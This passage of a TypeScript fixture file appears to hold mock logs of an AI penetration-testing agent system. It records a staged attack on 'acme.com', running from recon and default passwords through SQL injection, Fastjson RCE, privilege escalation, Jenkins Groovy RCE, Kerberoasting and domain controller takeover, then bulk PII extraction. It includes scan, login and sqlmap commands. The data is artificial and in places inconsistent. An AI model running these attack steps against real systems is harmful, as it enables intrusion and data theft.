      ts: T("2026-07-25T22:05:00Z"),
    },
    {
      id: "faGit",
      type: "fact",
      payload: P({ summary: ".git is downloadable; git-dumper recovered the backend source code" }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "faCreds",
      type: "fact",
      payload: P({ summary: "Source config.php hardcodes DB password sa / Acme@2021 (likely reused internally)" }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:35:00Z"),
    },
    {
      id: "fa3",
      type: "fact",
      payload: P({ summary: "shop fingerprint matches Fastjson 1.2.24 (has a known deserialization RCE)" }),
      priority: 0,
      state: "open",
      origin: "work#6",
      ts: T("2026-07-25T14:40:00Z"),
    },
    {
      id: "fa4",
      type: "fact",
      payload: P({ summary: "Reverse shell succeeded: www-data@dmz-web01(10.0.20.15), located in the DMZ segment" }),
      priority: 0,
      state: "open",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fa5",
      type: "fact",
      payload: P({ summary: "sudo -l: (ALL) NOPASSWD: /usr/bin/python3 → can escalate to root" }),
      priority: 0,
      state: "open",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fa6",
      type: "fact",
      payload: P({
        summary:
          "The foothold's second NIC connects directly to the internal 10.10.10.0/24 (crossing the DMZ boundary)",
      }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T20:40:00Z"),
    },
    {
      id: "fa7",
      type: "fact",
      payload: P({
        summary:
          "Internal live hosts: 10.10.10.10 DC01 (domain controller) / 10.10.10.5 FS01 (SMB) / 10.10.10.20 JENKINS",
      }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T21:00:00Z"),
    },
    {
      id: "fa8",
      type: "fact",
      payload: P({ summary: "The JENKINS console /script has no authentication and can run Groovy directly" }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T21:45:00Z"),
    },
    {
      id: "fa9",
      type: "fact",
      payload: P({
        summary:
          "Exported the plaintext password of domain account acme\\svc_deploy from the Jenkins credentials store",
      }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T22:10:00Z"),
    },
    {
      id: "fa10",
      type: "fact",
      payload: P({ summary: "Kerberoasted svc_sql's TGS; hashcat cracked the password Sql@2020" }),
      priority: 0,
      state: "open",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },

    // ── Findings ──
    {
      id: "fi1",
      type: "finding",
      payload: P({ summary: "Admin default credentials admin/admin123" }),
      priority: 0,
      state: "confirmed",
      origin: "work#2",
      ts: T("2026-07-26T03:50:00Z"),
    },
    {
      id: "fi2",
      type: "finding",
      payload: P({ summary: "SQL injection (search q) can read the acme_prod database" }),
      priority: 0,
      state: "confirmed",
      origin: "work#4",
      ts: T("2026-07-26T01:20:00Z"),
    },
    {
      id: "fi3",
      type: "finding",
      payload: P({ summary: "IDOR: /v1/orders?id= can read other users' orders" }),
      priority: 0,
      state: "confirmed",
      origin: "work#5",
      ts: T("2026-07-26T02:44:00Z"),
    },
    {
      id: "fiSrc",
      type: "finding",
      payload: P({ summary: "Source leak + hardcoded database credentials (sa/Acme@2021)" }),
      priority: 0,
      state: "confirmed",
      origin: "workG",
      ts: T("2026-07-25T20:36:00Z"),
    },
    {
      id: "fiRce",
      type: "finding",
      payload: P({ summary: "shop Fastjson deserialization RCE, gaining command execution on the server" }),
      priority: 0,
      state: "confirmed",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fiPriv",
      type: "finding",
      payload: P({
        summary: "Local privilege escalation to root on the DMZ foothold (sudo NOPASSWD misconfiguration)",
      }),
      priority: 0,
      state: "confirmed",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fiJenkins",
      type: "finding",
      payload: P({ summary: "Internal Jenkins unauthenticated Groovy → server RCE" }),
      priority: 0,
      state: "confirmed",
      origin: "work#11",
      ts: T("2026-07-25T21:50:00Z"),
    },
    {
      id: "fiKerb",
      type: "finding",
      payload: P({ summary: "Kerberoasting cracked the domain service account svc_sql's password" }),
      priority: 0,
      state: "confirmed",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },
    {
      id: "fiDC",
      type: "finding",
      payload: P({ summary: "Took over domain controller DC01 (Domain Admin) — internal objective achieved" }),
      priority: 0,
      state: "confirmed",
      origin: "work#13",
      ts: T("2026-07-26T00:20:00Z"),
    },

    // ── Hints (injected by the main agent) ──
    {
      id: "h1",
      type: "hint",
      payload: P({ summary: "The admin is Element-UI; try the default password list first" }),
      priority: 5,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-26T03:20:00Z"),
    },
    {
      id: "h2",
      type: "hint",
      payload: P({
        summary: "Hit Jenkins first on the internal network: unauthenticated /script is a direct Groovy RCE",
      }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T21:20:00Z"),
    },
    {
      id: "h3",
      type: "hint",
      payload: P({
        summary: "Spray that DB password from the source across the internal network; it's probably reused",
      }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T23:10:00Z"),
    },
  ],
  edges: [
    // Root → goals
    { src: "root", dst: "g1", rel: "spawns" },
    { src: "root", dst: "g2", rel: "spawns" },
    { src: "root", dst: "g3", rel: "spawns" },
    { src: "root", dst: "g4", rel: "spawns" },
    // Goals → intents
    { src: "g1", dst: "i1", rel: "spawns" },
    { src: "g1", dst: "i2", rel: "spawns" },
    { src: "g1", dst: "i3", rel: "spawns" },
    { src: "g2", dst: "i4", rel: "spawns" },
    { src: "g2", dst: "i5", rel: "spawns" },
    { src: "g2", dst: "ig", rel: "spawns" },
    { src: "g3", dst: "i6", rel: "spawns" },
    { src: "g3", dst: "i7", rel: "spawns" },
    { src: "g3", dst: "i8", rel: "spawns" },
    { src: "g4", dst: "i9", rel: "spawns" },
    { src: "g4", dst: "i10", rel: "spawns" },
    { src: "g4", dst: "i11", rel: "spawns" },
    { src: "g4", dst: "i12", rel: "spawns" },
    { src: "g4", dst: "i13", rel: "spawns" },
    // Intents → facts / findings (yields)
    { src: "i1", dst: "fa1", rel: "yields" },
    { src: "i4", dst: "fa2", rel: "yields" },
    { src: "i2", dst: "fi1", rel: "yields" },
    { src: "i4", dst: "fi2", rel: "yields" },
    { src: "i5", dst: "fi3", rel: "yields" },
    { src: "ig", dst: "faGit", rel: "yields" },
    { src: "ig", dst: "faCreds", rel: "yields" },
    { src: "ig", dst: "fiSrc", rel: "yields" },
    { src: "i6", dst: "fa3", rel: "yields" },
    { src: "i7", dst: "fa4", rel: "yields" },
    { src: "i7", dst: "fiRce", rel: "yields" },
    { src: "i8", dst: "fa5", rel: "yields" },
    { src: "i8", dst: "fiPriv", rel: "yields" },
    { src: "i9", dst: "fa6", rel: "yields" },
    { src: "i9", dst: "fa7", rel: "yields" },
    { src: "i11", dst: "fa8", rel: "yields" },
    { src: "i11", dst: "fa9", rel: "yields" },
    { src: "i11", dst: "fiJenkins", rel: "yields" },
    { src: "i12", dst: "fa10", rel: "yields" },
    { src: "i12", dst: "fiKerb", rel: "yields" },
    { src: "i13", dst: "fiDC", rel: "yields" },
    // Facts → new intents (fact-driven multi-layer progression)
    { src: "fa3", dst: "i7", rel: "derived_from" },
    { src: "fa4", dst: "i8", rel: "derived_from" },
    { src: "fa4", dst: "i9", rel: "derived_from" },
    { src: "faCreds", dst: "i10", rel: "derived_from" },
    { src: "fa7", dst: "i11", rel: "derived_from" },
    { src: "fa7", dst: "i12", rel: "derived_from" },
    { src: "fa9", dst: "i13", rel: "derived_from" },
    { src: "fa10", dst: "i13", rel: "derived_from" },
    // Hints → intents
    { src: "h1", dst: "i2", rel: "derived_from" },
    { src: "h2", dst: "i11", rel: "derived_from" },
    { src: "h3", dst: "i10", rel: "derived_from" },
    // Findings → prove goals met
    { src: "fi1", dst: "g1", rel: "proves" },
    { src: "fiRce", dst: "g3", rel: "proves" },
    { src: "fiDC", dst: "g4", rel: "proves" },
  ],
};

export const intents: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent");
export const frontier: TaskNode[] = explorationGraph.nodes.filter(
  (n) => n.type === "intent" && (n.state === "open" || n.state === "running"),
);

// ── Activity (execution process) ────────────────────────────────────────────
// The sessions-tab derives conversations from "intents" (session.id = intent.id), transcript = the activity stream
// matching intent_id. planner = worker "planner", main agent = worker "mainagent".
// Each worker conversation contains the full tool execution chain (tool_use → tool_result → … → result).
export const activity: Activity[] = [
  // planner — full decision chain each round: read the situation → pull worker output for comparison → judge goals → add_intent to dispatch directions
  // ── Round 0 · Goal breakdown and first batch of intents (2026-07-24 09:12) ──
  { seq: 1000, worker: "planner", ts: T("2026-07-24T09:12:10Z"), kind: "round", summary: "Round 0 · Goal breakdown" },
  {
    seq: 1001,
    worker: "planner",
    ts: T("2026-07-24T09:12:25Z"),
    kind: "thinking",
    summary:
      "graph_overview: the goals layer has already broken down the goals — g1 'Gain admin access to acme.com', g2 'Read sensitive user data', both open; facts=0, recent_facts empty (the graph is basically blank, no worker output yet). The only in-scope assets are the root domain acme.com + one /24. Initial attack surface read: five entry points www / admin / api / shop / vpn. With no facts in the graph, I can only do [extremely lightweight read-only probing] to make the initial intents concrete; I must never do the actual work in the plan.",
  },
  {
    seq: 1002,
    worker: "planner",
    ts: T("2026-07-24T09:12:40Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary: "curl -sI https://acme.com; curl -sI https://admin.acme.com",
    detail:
      "The opening situation is almost blank; do ≤3 read-only probes to calibrate the direction of the initial intents (no enumeration/verification — that's the worker's job).",
  },
  {
    seq: 1003,
    worker: "planner",
    ts: T("2026-07-24T09:12:52Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary:
      "acme.com → 302 → www; Server: nginx/1.24.0\nadmin.acme.com → 200, X-Powered-By absent, body matches element-ui/vue signatures",
    detail:
      "admin is a standalone admin login page; the five entry points are confirmed valid, so the initial intent descriptions can be made precise.",
  },
  {
    seq: 1004,
    worker: "planner",
    ts: T("2026-07-24T09:13:00Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: "add_intent × 4 (batch-dispatch the first exploration directions)",
    detail:
      "intents=[\n  { summary: 'Full acme.com subdomain enumeration + live-host port/service identification to map the attack surface', asset_ids: [acme.com], priority: 6 },\n  { summary: 'admin.acme.com default/weak password testing (Element-UI login, no CAPTCHA)', asset_ids: [admin], priority: 9 },\n  { summary: 'SQL injection probing on the www.acme.com/search q parameter', asset_ids: [www], priority: 8 },\n  { summary: 'Broken access control (IDOR) testing of the api.acme.com order API', asset_ids: [api], priority: 8 },\n]\nparent_ids all empty (brand-new top-level directions, falling back to the origin fact).",
  },
  {
    seq: 1005,
    worker: "planner",
    ts: T("2026-07-24T09:13:02Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: "4 intents created → ids=[i1, i2, i4, i5], linked into the frontier",
    detail:
      "Deliberately keep the routes diverse: i1 recon + i2 (g1 auth route) + i4/i5 (g2 data route), two independent mechanisms in parallel, not converging too early.",
  },
  {
    seq: 1006,
    worker: "planner",
    ts: T("2026-07-24T09:13:05Z"),
    kind: "text",
    summary:
      "Dispatched the first 4 intents this round: i1 asset recon, i2 admin passwords, i4 injection, i5 API broken access control. g1 goes via i2, g2 via i4/i5, each goal advancing through an independent entry point. Escalate based on lineage once the workers produce facts.",
  },

  // ── Round 1 · Attack surface escalation (2026-07-25 14:12) ──
  {
    seq: 1100,
    worker: "planner",
    ts: T("2026-07-25T14:12:00Z"),
    kind: "round",
    summary: "Round 1 · Attack surface escalation",
  },
  {
    seq: 1101,
    worker: "planner",
    ts: T("2026-07-25T14:12:15Z"),
    kind: "thinking",
    summary:
      "Against recent_facts: workG returned faGit '.git is downloadable, git-dumper recovered the backend source' and faCreds 'config.php hardcodes sa/Acme@2021 (likely reused internally)'; work#6 fingerprinting returned fa3 'shop matches Fastjson 1.2.24 (has a known deserialization RCE)'. Two [material new mechanisms]: ① the hardcoded DB password may be reused across the internal network; ② Fastjson has a mature RCE technique. This opens an entry point [fundamentally different] from the existing auth/injection routes — breaking into the DMZ directly via a shop RCE. Pull the faGit detail first to verify the artifacts.",
  },
  {
    seq: 1102,
    worker: "planner",
    ts: T("2026-07-25T14:12:28Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary: "node_detail(faGit) — verify workG's source-recovery artifacts",
    detail:
      "Before add_intent, see what the worker actually recovered, to avoid guessing a direction from fingerprints alone.",
  },
  {
    seq: 1103,
    worker: "planner",
    ts: T("2026-07-25T14:12:35Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary:
      "faGit evidence: git-dumper recovered config.php / db.php / order_api.php; config.php contains $db=['host'=>'10.10.10.5','user'=>'sa','pass'=>'Acme@2021']",
    detail:
      "The hardcoded value points to internal 10.10.10.5(FS01), corroborating faCreds' 'reused internally' inference — this credential set is worth reusing once an RCE lands.",
  },
  {
    seq: 1104,
    worker: "planner",
    ts: T("2026-07-25T14:12:50Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: "add_intent × 2 (Fastjson breach chain; serial step-by-step, dispatch the executable step first)",
    detail:
      "intents=[\n  { summary: 'shop.acme.com component fingerprint deep dive + precise Fastjson 1.2.24 CVE correlation (confirm the gadget chain)', asset_ids: [shop], parent_ids: [fa3], priority: 7 },\n  { summary: 'Build a Fastjson deserialization payload to trigger a shop RCE and get a reverse shell', asset_ids: [shop], parent_ids: [fa3], priority: 9 },\n]\nNote: this is a strongly dependent serial chain; TodoWrite already records the three steps 'fingerprint → RCE → foothold privesc'. Only the first two are dispatched this round (privesc depends on the shell output, dispatched next round).",
  },
  {
    seq: 1105,
    worker: "planner",
    ts: T("2026-07-25T14:12:52Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: "2 intents created → ids=[i6, i7], linked into lineage from fa3",
  },
  {
    seq: 1106,
    worker: "planner",
    ts: T("2026-07-25T14:13:00Z"),
    kind: "text",
    summary:
      "Situation escalated: source + hardcoded internal password + Fastjson RCE form a brand-new breach route. Already asked the goals layer to register g3 'Break through the DMZ from the internet and establish an internal foothold', dispatched i6 (fingerprint/CVE correlation), i7 (trigger RCE). The DMZ privesc step depends on the shell; recorded as a todo for next round.",
  },

  // ── Round 2 · Foothold established, pivoting to the internal network (2026-07-25 20:25) ──
  {
    seq: 1200,
    worker: "planner",
    ts: T("2026-07-25T20:25:00Z"),
    kind: "round",
    summary: "Round 2 · Foothold established, pivoting to the internal network",
  },
  {
    seq: 1201,
    worker: "planner",
    ts: T("2026-07-25T20:25:18Z"),
    kind: "thinking",
    summary:
      "Against lineage: i7 returned fa4 'reverse shell www-data@dmz-web01(10.0.20.15), located in the DMZ segment'; the privesc chain returned fa5 'sudo -l matches NOPASSWD python3 → can escalate to root', fa6 'the foothold's second NIC connects directly to the internal 10.10.10.0/24'. g3's acceptance criteria (breach DMZ + establish foothold) are directly satisfied by fa4+fa6. Verify fa6's internal reachability before prove_goal.",
  },
  {
    seq: 1202,
    worker: "planner",
    ts: T("2026-07-25T20:25:30Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary: "node_detail(fa6) — confirm the dual NIC and internal reachability",
  },
  {
    seq: 1203,
    worker: "planner",
    ts: T("2026-07-25T20:25:38Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary:
      "fa6 evidence: ip a → eth0 10.0.20.15(DMZ) / eth1 10.10.10.15(internal); ping 10.10.10.10 succeeds, confirming the DMZ boundary is crossed",
  },
  {
    seq: 1204,
    worker: "planner",
    ts: T("2026-07-25T20:25:50Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: "prove_goal(g3, evidence=fa6)",
    detail:
      "reason: i7 RCE got the DMZ foothold (fa4), fa5 escalated to root, fa6 proves the second NIC connects directly to the internal network and pings DC01 — 'break through the DMZ and establish an internal foothold' is accepted.",
  },
  {
    seq: 1205,
    worker: "planner",
    ts: T("2026-07-25T20:25:52Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: "goal g3 → met (evidence fa6 linked); g1/g2/g4 still unmet, task continues",
  },
  {
    seq: 1206,
    worker: "planner",
    ts: T("2026-07-25T20:26:10Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: "add_intent × 4 (lateral movement from the foothold as a pivot)",
    detail:
      "intents=[\n  { summary: 'Use dmz-web01 as a pivot for internal 10.10.10.0/24 host discovery and port identification', asset_ids: [dmz-web01], parent_ids: [fa6], priority: 8 },\n  { summary: 'Lateral movement: reuse the hardcoded password sa/Acme@2021 for credential reuse and password spraying', parent_ids: [faCreds], priority: 8 },\n  { summary: 'Internal Jenkins(10.10.10.20) unauthenticated /script Groovy execution (RCE)', parent_ids: [fa6], priority: 9 },\n  { summary: 'Kerberoast the domain service accounts and crack them offline', parent_ids: [fa6], priority: 8 },\n]\nHost discovery is the prerequisite (dispatched first); the other three are parallel lateral-exploration dimensions.",
  },
  {
    seq: 1207,
    worker: "planner",
    ts: T("2026-07-25T20:26:12Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: "4 intents created → ids=[i9, i10, i11, i12]",
  },
  {
    seq: 1208,
    worker: "planner",
    ts: T("2026-07-25T20:26:20Z"),
    kind: "text",
    summary:
      "g3 met, the attack surface moves from external to internal. Asked to register g4 'Move laterally internally and take over the internal target, domain controller DC01', dispatched i9 (host discovery) + i10/i11/i12 three parallel lateral moves. Credential reuse is anchored directly on faCreds — the password from the external source leak feeds internal lateral movement.",
  },

  // ── Round 3 · Objective-achieved review (2026-07-26 00:25) ──
  {
    seq: 1300,
    worker: "planner",
    ts: T("2026-07-26T00:25:00Z"),
    kind: "round",
    summary: "Round 3 · Objective-achieved review",
  },
  {
    seq: 1301,
    worker: "planner",
    ts: T("2026-07-26T00:25:16Z"),
    kind: "thinking",
    summary:
      "Against this round's worker output: i9→fa7 'internal live hosts DC01/FS01/JENKINS'; i11→fa8 'Jenkins /script unauthenticated Groovy' + fa9 'exported acme\\svc_deploy plaintext password from the Jenkins credentials store'; i12→fa10 'Kerberoast svc_sql TGS, hashcat cracked Sql@2020'. svc_deploy belongs to Domain Admins; i13 already used it with psexec to take over DC01 and secretsdump. g4 acceptance (take over DC01) should be met; verify the finding evidence chain before signing off.",
  },
  {
    seq: 1302,
    worker: "planner",
    ts: T("2026-07-26T00:25:30Z"),
    kind: "tool_use",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary: "list_findings — verify the confirmation evidence for the DC01 compromise",
  },
  {
    seq: 1303,
    worker: "planner",
    ts: T("2026-07-26T00:25:40Z"),
    kind: "tool_result",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary:
      "F-09 'full control of domain controller DC01 / secretsdump exported all domain hashes' critical (evidence: psexec svc_deploy@10.10.10.10 + NTDS.dit dump); the upstream chain fa9→fa10→i13 is complete",
  },
  {
    seq: 1304,
    worker: "planner",
    ts: T("2026-07-26T00:25:52Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary: "prove_goal(g4, evidence=F-09)",
    detail:
      "reason: Jenkins leaked svc_deploy (Domain Admin) → psexec took control of DC01 → secretsdump of all domain hashes; F-09 confirmed, 'take over the internal target domain controller DC01' achieved.",
  },
  {
    seq: 1305,
    worker: "planner",
    ts: T("2026-07-26T00:25:54Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary: "goal g4 → met; system note: g2 still open, not the last goal, the task is not fully wrapped up",
  },
  {
    seq: 1306,
    worker: "planner",
    ts: T("2026-07-26T00:26:10Z"),
    kind: "text",
    summary:
      "g4 wrapped up, the external–internal chain is fully connected (external RCE → DMZ → internal → domain controller). Comparing uncovered directions one by one: g2 'Read sensitive user data' still needs the final push, but the existing i3 (admin user API) + i5 (API IDOR) already cover that direction and are both running. No [fundamentally different uncovered direction] this round — per the restraint principle, 0 new intents, wait for i3/i5 output.",
  },

  // ── Round 4 · Admin achieved, closing in on g2 (2026-07-26 03:55) ──
  {
    seq: 1400,
    worker: "planner",
    ts: T("2026-07-26T03:55:00Z"),
    kind: "round",
    summary: "Round 4 · Admin achieved, closing in on g2",
  },
  {
    seq: 1401,
    worker: "planner",
    ts: T("2026-07-26T03:55:14Z"),
    kind: "thinking",
    summary:
      "Against recent_facts: work#2 used Acme@2021 from faCreds to hit the admin console (i2 done), gaining admin access — g1 is accepted, prove_goal to sign it off first. Then do a [quantitative acceptance check]: g2 'Read sensitive user data' currently only has i3/i5 touching the API surface and has not actually pulled bulk data; measured, it does not meet the bar, so prove_goal is [forbidden]; instead raise priority and add data-extraction intents to fill the gap.",
  },
  {
    seq: 1402,
    worker: "planner",
    ts: T("2026-07-26T03:55:26Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: "prove_goal(g1, evidence=fa1)",
    detail:
      "reason: i2 used the externally leaked hardcoded password Acme@2021 to log into the admin console (Element-UI) successfully, gaining admin access; g1 achieved.",
  },
  {
    seq: 1403,
    worker: "planner",
    ts: T("2026-07-26T03:55:28Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: "goal g1 → met; remaining unmet: g2",
  },
  {
    seq: 1404,
    worker: "planner",
    ts: T("2026-07-26T03:55:40Z"),
    kind: "thinking",
    summary:
      "g2 quantitative check: the goal requires 'read sensitive user data' = actually obtaining bulk user records. findings in graph_overview still has no 'successfully exported user data' entry, and i3/i5 are both running without returning extraction results — measured, it does not meet the bar. Strictly forbid marking it met early on the grounds of 'already in the admin, basically done'; keep dispatching intents to close the gap.",
  },
  {
    seq: 1405,
    worker: "planner",
    ts: T("2026-07-26T03:55:52Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary: "add_intent × 2 (close in on g2 data extraction, raise priority)",
    detail:
      "intents=[\n  { summary: 'Logged into the admin console; enumerate the user management/export endpoints and bulk-pull sensitive user fields', asset_ids: [admin], parent_ids: [fa1], priority: 9 },\n  { summary: 'api.acme.com order IDOR: iterate order_id to bulk-pull user orders/PII', asset_ids: [api], parent_ids: [fa2], priority: 9 },\n]\nNote: i3/i5 are already running; this round escalates with more precise extraction descriptions + higher priority (→9), without dispatching duplicate synonymous intents.",
  },
  {
    seq: 1406,
    worker: "planner",
    ts: T("2026-07-26T03:55:54Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary: "2 intents updated → ids=[i3, i5] (priority raised to 9, descriptions refined to 'bulk extraction')",
  },
  {
    seq: 1407,
    worker: "planner",
    ts: T("2026-07-26T03:55:58Z"),
    kind: "text",
    summary:
      "g1 achieved (3 of 4 now met: g1/g3/g4). g2 strictly holds to quantitative acceptance — just reaching the admin doesn't count; bulk user data must be obtained before signing off. Already raised i3/i5 to priority 9 and refined them into extraction intents; once the workers report back, the whole task can be wrapped up.",
  },

  // work#1 · i1 subdomain enumeration and port scanning (done)
  {
    seq: 10,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:00Z"),
    kind: "thinking",
    summary: "Passive subdomain recon first, then port/service identification on live hosts.",
  },
  {
    seq: 11,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11",
    summary: "subfinder -d acme.com -silent | httpx -silent -sc -title",
  },
  {
    seq: 12,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:22:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11",
    summary:
      "www.acme.com [200] Acme Corp\nadmin.acme.com [200] Acme Admin login\napi.acme.com [401]\nshop.acme.com [200]\nvpn.acme.com [200]",
    detail: "5 live subdomains, of which admin is the admin login page.",
  },
  {
    seq: 13,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:23:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12",
    summary: "nmap -sV -T4 -p- 203.0.113.10",
  },
  {
    seq: 14,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:26:40Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12",
    summary: "22/tcp ssh OpenSSH 8.9p1\n80/tcp http nginx 1.24.0\n443/tcp https nginx 1.24.0",
    detail: "22/80/443 open.",
  },
  {
    seq: 15,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:00Z"),
    kind: "tool_use",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "upsert_asset × 6 (subdomains + services)",
  },
  {
    seq: 16,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:01Z"),
    kind: "tool_result",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "6 assets upserted",
  },
  {
    seq: 17,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:40:00Z"),
    kind: "result",
    summary: "Asset recon complete; discovered admin console admin.acme.com, returned to the graph.",
    input_tokens: 96000,
    output_tokens: 6100,
    cache_read_tokens: 61000,
    cache_write_tokens: 9000,
  },

  // work#2 · i2 admin default password (done, proves g1)
  {
    seq: 20,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:31:00Z"),
    kind: "thinking",
    summary:
      "The admin is Element-UI; the login endpoint has no CAPTCHA and no rate limit. Try the default password list first, then a dictionary.",
  },
  {
    seq: 21,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t21",
    summary: "curl -s -d 'username=admin&password=admin' https://admin.acme.com/login -o /dev/null -w '%{http_code}'",
  },
  {
    seq: 22,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t21",
    summary: "401",
    detail: "admin/admin failed.",
  },
  {
    seq: 23,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t22",
    summary: "curl -si -d 'username=admin&password=admin123' https://admin.acme.com/login",
  },
  {
    seq: 24,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:33Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t22",
    summary: "HTTP/1.1 302 Found\nSet-Cookie: session=eyJ…; HttpOnly\nLocation: /dashboard",
    detail: "admin/admin123 logged in successfully, obtaining the session cookie.",
  },
  {
    seq: 25,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:10Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t23",
    summary: "curl -s -b 'session=eyJ…' https://admin.acme.com/dashboard | grep -o '<title>[^<]*'",
  },
  {
    seq: 26,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:12Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t23",
    summary: "<title>Acme Admin · Console",
    detail: "Confirmed we reached the admin console.",
  },
  {
    seq: 27,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: "report_finding(Default Credentials, high)",
  },
  {
    seq: 28,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: "finding f-6 recorded and linked to goal g1 (proves)",
  },
  {
    seq: 29,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:50:00Z"),
    kind: "result",
    summary: "Admin default password confirmed; goal ① achieved.",
    input_tokens: 72000,
    output_tokens: 4800,
    cache_read_tokens: 48000,
    cache_write_tokens: 7200,
  },

  // work#4 · i4 SQL injection (done)
  {
    seq: 40,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:01:00Z"),
    kind: "thinking",
    summary:
      "The search?q= result page concatenates q into the title; manually add a single quote first to check for an error.",
  },
  {
    seq: 41,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t41",
    summary: "curl -s \"https://www.acme.com/search?q=1'\" | grep -i 'sql\\|syntax'",
  },
  {
    seq: 42,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:04Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t41",
    summary: "Unclosed quotation mark ... near '1'.",
    detail: "Signs of MSSQL error-based injection.",
  },
  {
    seq: 43,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:03:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t42",
    summary: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs --level 2",
  },
  {
    seq: 44,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t42",
    summary:
      "Parameter: q (GET) — error-based, MSSQL\navailable databases [4]: acme_prod, information_schema, master, tempdb",
    detail: "Confirmed injectable; enumerated 4 databases.",
  },
  {
    seq: 45,
    worker: "work#4",
